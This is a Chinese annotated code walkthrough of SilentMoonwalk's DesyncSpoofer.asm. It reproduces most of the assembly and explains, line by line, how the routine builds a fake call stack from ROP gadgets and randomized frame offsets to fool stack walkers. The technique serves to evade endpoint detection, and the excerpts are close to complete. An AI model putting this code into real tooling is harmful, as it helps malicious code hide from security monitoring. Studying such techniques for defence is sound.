# 拆解注释：`DesyncSpoofer.asm`（SilentMoonwalk 的 Desync 伪造调用栈）

- 原文件：`上游原文/SilentMoonwalk/SilentMoonwalk/include/asm/DesyncSpoofer.asm`，行范围 1–236（全文；正文注释覆盖 20–233）
- 配套：`上游原文/SilentMoonwalk/SilentMoonwalk/include/Spoof.h`（`SPOOFER` 结构定义与常量）、`上游原文/SilentMoonwalk/SilentMoonwalk/SilentMoonwalk.cpp`（调用方，行 190–207 循环）
- 上游：klezvirus/SilentMoonwalk，commit `c9ad49f9d0a0e84c6345a991b82e011b03f6f8a6`，BSD-3-Clause（`上游原文/SilentMoonwalk/LICENSE`）
- 说明：代码为节选（省略空行和纯注释行），行号对应上游文件；注释为整理者所加。仅静态阅读，未编译、未汇编。

## 1. 结构定义与常量（行 13–59）

`Spoof.h:3-5` 定义了汇编中直接比较的字节常量：`JMP_RBX 9215`（即 `0xff 0x23`，小端读出为 `0x23 0xff`，也就是 `jmp qword ptr [rbx]`）、`ADD_RSP_0x38 952402760`（`0x4883C438`，`add rsp, 0x38`）、`RET 0xc3`。`DesyncSpoofer.asm:20-59` 的 `SPOOFER STRUCT` 是 `Spoof.h:7-54` 的同序镜像，C 与汇编共享同一块内存布局，所以汇编直接写 `[rcx].SPOOFER.XXX` 取字段。

```asm
SPOOFER STRUCT        ; DesyncSpoofer.asm:20-59；与 Spoof.h:7-54 的 typedef struct SPOOFER 一一对应
    KernelBaseAddress               DQ ?  ; 22  kernelbase 基址（供上层排查用）
    KernelBaseAddressEnd            DQ ?  ; 23  基址+大小（作者注释“completely useless”）
    RtlUserThreadStartAddress       DQ ?  ; 25  ntdll!RtlUserThreadStart 地址
    BaseThreadInitThunkAddress      DQ ?  ; 26  kernel32!BaseThreadInitThunk 地址
    FirstFrameFunctionPointer       DQ ?  ; 28  第一帧假函数入口
    SecondFrameFunctionPointer      DQ ?  ; 29  第二帧假函数入口
    JmpRbxGadget                    DQ ?  ; 30  jmp [rbx] 字节串所在地址
    AddRspXGadget                   DQ ?  ; 31  add rsp, X; ret 字节串所在地址
    FirstFrameSize                  DQ ?  ; 33  第一帧的函数栈帧大小
    FirstFrameRandomOffset          DQ ?  ; 34  第一帧入口的随机偏移
    SecondFrameSize                 DQ ?  ; 35  第二帧的函数栈帧大小
    SecondFrameRandomOffset         DQ ?  ; 36  第二帧入口的随机偏移
    JmpRbxGadgetFrameSize           DQ ?  ; 37  gadget 所在函数的栈帧大小
    AddRspXGadgetFrameSize          DQ ?  ; 38  同上（add rsp gadget）
    RtlUserThreadStartFrameSize     DQ ?  ; 40
    BaseThreadInitThunkFrameSize    DQ ?  ; 41
    StackOffsetWhereRbpIsPushed     DQ ?  ; 43  第二帧中 push rbp 的栈偏移
    JmpRbxGadgetRef                 DQ ?  ; 45  栈上“指向 jmp rbx gadget 的指针”的位置
    SpoofFunctionPointer            DQ ?  ; 46  真正被调用的目标函数
    ReturnAddress                   DQ ?  ; 47  真实调用方的返回地址
    Nargs                           DQ ?  ; 49  目标函数参数个数
    Arg01 DQ ?                            ; 50-57 8 个参数
    ...
    Arg08 DQ ?
SPOOFER ENDS
```

## 2. `get_current_rsp`（行 63–67）

```asm
get_current_rsp proc        ; 63
    mov rax, rsp            ; 64  返回调用者视角的 RSP
    add rax, 8              ; 65  跳过 call 压入的返回地址
    ret                     ; 66
get_current_rsp endp        ; 67
```

作者在 C 侧没有使用它来做返回地址（`SilentMoonwalk.cpp:351-357` 注释 `DO NOT USE`），最终用的是 `_AddressOfReturnAddress()`。

## 3. `spoof_call` 序言与 ROP 帧搭建（行 69–144）

```asm
spoof_call proc             ; 69  fastcall：rcx = PSPOOFER
    mov [rsp+08h], rbp      ; 73  把原 rbp 存到调用者影子区
    mov [rsp+10h], rbx      ; 74  把原 rbx 存到影子区
    mov rbx, [rcx].SPOOFER.JmpRbxGadget   ; 78
    mov [rsp+18h], rbx      ; 79  把 jmp [rbx] gadget 地址写到影子区
    mov rbx, rsp            ; 80
    add rbx, 18h            ; 81
    mov [rcx].SPOOFER.JmpRbxGadgetRef, rbx ; 82  记下“指向 gadget 的栈指针”
    mov rbp, rsp            ; 90  RBP=原栈基，之后 RSP 走“desync 栈”
    lea rax, restore        ; 95  restore 的地址作为 ROP 终点
    push rax                ; 96
    lea rbx, [rsp]          ; 100 RBX 指向 restore 地址，供 jmp [rbx] 使用
```

到这里，真实控制流所需的所有返回地址都已经用“栈上的普通数据”伪装成返回地址了：`spoof_call` 自己的 `ret` 不会真正用到 RBP/RSP 原来的位置，而是由末尾的 ROP gadget 串把栈摆回去。关键是行 90：`rbp` 记着原栈，`rsp` 从此往下造一条“假栈”，之后中间这一段都是给栈回溯器看的。

```asm
    push [rcx].SPOOFER.FirstFrameFunctionPointer ; 108  第一帧返回地址（假函数入口）
    mov rax, [rcx].SPOOFER.FirstFrameRandomOffset ; 109
    add qword ptr [rsp], rax                     ; 110  加随机偏移：让每次栈都不同
    mov rax, [rcx].SPOOFER.ReturnAddress          ; 112
    sub rax, [rcx].SPOOFER.FirstFrameSize         ; 113  ReturnAddress - FirstFrameSize
    sub rsp, [rcx].SPOOFER.SecondFrameSize        ; 115  为第二帧留出栈空间
    mov r10, [rcx].SPOOFER.StackOffsetWhereRbpIsPushed ; 116
    mov [rsp+r10], rax                           ; 117  在“push rbp 的位置”写入算好的返回地址
```

行 112–117 是这套 desync 的核心：第一帧（`FirstFrameFunctionPointer`）被当成“调用者”，它的返回地址是 `ReturnAddress - FirstFrameSize`，而该值被放到第二帧的 `push rbp` 偏移处——因为回溯器按 unwind 信息算完第二帧后，会去 [rsp+offset] 读出第一帧的返回地址。这样回溯出来的一帧是“有人调用过它”的假象。

```asm
    push [rcx].SPOOFER.SecondFrameFunctionPointer ; 121  第二帧返回地址
    mov rax, [rcx].SPOOFER.SecondFrameRandomOffset ; 122
    add qword ptr [rsp], rax                      ; 123  同样加随机偏移
    sub rsp, [rcx].SPOOFER.JmpRbxGadgetFrameSize  ; 127
    push [rcx].SPOOFER.JmpRbxGadgetRef            ; 128  jmp [rbx] 需要 [rbx] = restore 地址
    sub rsp, [rcx].SPOOFER.AddRspXGadgetFrameSize ; 129
    mov r10, [rcx].SPOOFER.JmpRbxGadget           ; 130
    mov [rsp+38h], r10                           ; 131  把 gadget 地址放到 rsp+0x38
    push [rcx].SPOOFER.AddRspXGadget              ; 135  add rsp, X; ret 作为最后一跳
    mov rax, [rcx].SPOOFER.AddRspXGadgetFrameSize ; 136
    mov [rbp+28h], rax                           ; 137  留给 restore 用
    mov rax, [rcx].SPOOFER.SpoofFunctionPointer   ; 141  真正要调用的函数
    jmp parameter_handler                         ; 142
spoof_call endp             ; 144
```

行 127–137 的两段是 ROP 链本身：`add rsp, X; ret`（X 在 C 侧按参数个数调过立即数，`SilentMoonwalk.cpp:175`）把 rsp 弹回 restore 指向的位置；`jmp [rbx]` 的 rbx 指向了栈上保存 restore 地址的位置（行 100、行 82、行 128）。两者都在 `GetStackFrameSizeIgnoringUwopSetFpreg` 计算过的函数体内，所以栈回溯器读到它们时能给出正常的帧信息。

## 4. `restore`（行 146–151）

```asm
restore proc                ; 146
    mov rsp, rbp            ; 147  一次性把栈切回真实栈
    mov rbp, [rsp+08h]      ; 148  恢复 rbp
    mov rbx, [rsp+10h]      ; 149  恢复 rbx
    ret                     ; 150  返回到 spoof_call 的真实调用者
restore endp                ; 151
```

`restore` 是整条 ROP 链的收束点：回溯器看的是中途的“假栈”，而 CPU 实际返回时栈已被行 147 复位，所以调用目标函数不会破坏原函数的局部变量与返回地址。

## 5. 参数处理（行 153–233）

```asm
parameter_handler proc      ; 153
    mov r9, rax             ; 154  暂存目标函数地址（execute 用）
    mov rax, 8              ; 155
    mov r8, [rcx].SPOOFER.Nargs ; 156
    mul r8                  ; 157
    xchg r9, rax            ; 161  rax 回到目标函数地址
    cmp [rcx].SPOOFER.Nargs, 8 ; 162
    je handle_eight         ; 163  按参数个数跳入级联
    ...                     ; 164-177 七到一
    cmp [rcx].SPOOFER.Nargs, 0 ; 178
    je handle_none          ; 179
parameter_handler endp      ; 180
```

```asm
handle_eight proc           ; 182
    push r15                ; 183  保存 r15
    mov r15, [rcx].SPOOFER.Arg08 ; 184
    mov [rsp+48h], r15      ; 185  Windows x64：第 8 个参数在 rsp+0x48
    pop r15                 ; 186
    jmp handle_seven        ; 187
handle_eight endp           ; 188
```

`handle_seven` 到 `handle_five` 同样把 `Arg07`、`Arg06`、`Arg05` 写到 `[rsp+40h]`、`[rsp+38h]`、`[rsp+30h]`——正好是 Windows x64 调用约定里第 5–8 个参数（栈参数）的位置。因为此时 rsp 指向的是伪造栈的顶部（`restore` 地址被压入后 `lea rbx,[rsp]`，真实 rsp 顶上是假帧），第 5–8 参数就自然落在很靠近 rsp 的地方。

```asm
handle_four proc            ; 210
    mov r9, [rcx].SPOOFER.Arg04 ; 211  第 4 参数 → r9
    jmp handle_three        ; 212
handle_three proc           ; 214
    mov r8, [rcx].SPOOFER.Arg03 ; 215  第 3 参数 → r8
    jmp handle_two          ; 216
handle_two proc             ; 218
    mov rdx, [rcx].SPOOFER.Arg02 ; 219 第 2 参数 → rdx
    jmp handle_one          ; 220
handle_one proc             ; 222
    mov rcx, [rcx].SPOOFER.Arg01 ; 223 第 1 参数 → rcx（覆盖掉 PSPOOFER）
    jmp handle_none         ; 224
handle_none proc            ; 227
    jmp execute             ; 228
execute proc                ; 231
    jmp qword ptr rax       ; 232  直接跳到目标函数，不压返回地址
execute endp                ; 233
```

注意 `execute` 用的是 `jmp` 而不是 `call`：目标函数看到的“返回地址”是前面 ROP 链安排的栈内容（即先落到 `add rsp; ret` gadget），不是 `spoof_call` 的调用者。

## 6. 要点

- `spoof_call` 把真实 `rbp` 存到调用者影子区，并把 `rbp` 当成“原栈锚点”；从行 90 起 rsp 被下移，中间一切写入都是一条只有栈回溯器才用的“镜像栈”。
- 帧顺序是：`[RtlUserThreadStart 之下的假第一帧] ← 第二帧 ← jmp rbx gadget ← add rsp gadget`，CPU 走的是 ROP，回溯器读到的是按 unwind 信息“合理”的帧链。
- 随机偏移（行 109–110、122–123）使每次运行的假返回地址不同，是直接对抗“栈上有静态特征”的做法。
- `restore` 把 rsp 一次性复位，所以伪造只发生在调用目标函数的那一刻，目标函数返回后调用者完全不知情。
- 汇编假定 `rcx` 始终指向 `SPOOFER`；`parameter_handler` 把 `rcx` 改写成 `Arg01` 后就不再有人用它了。
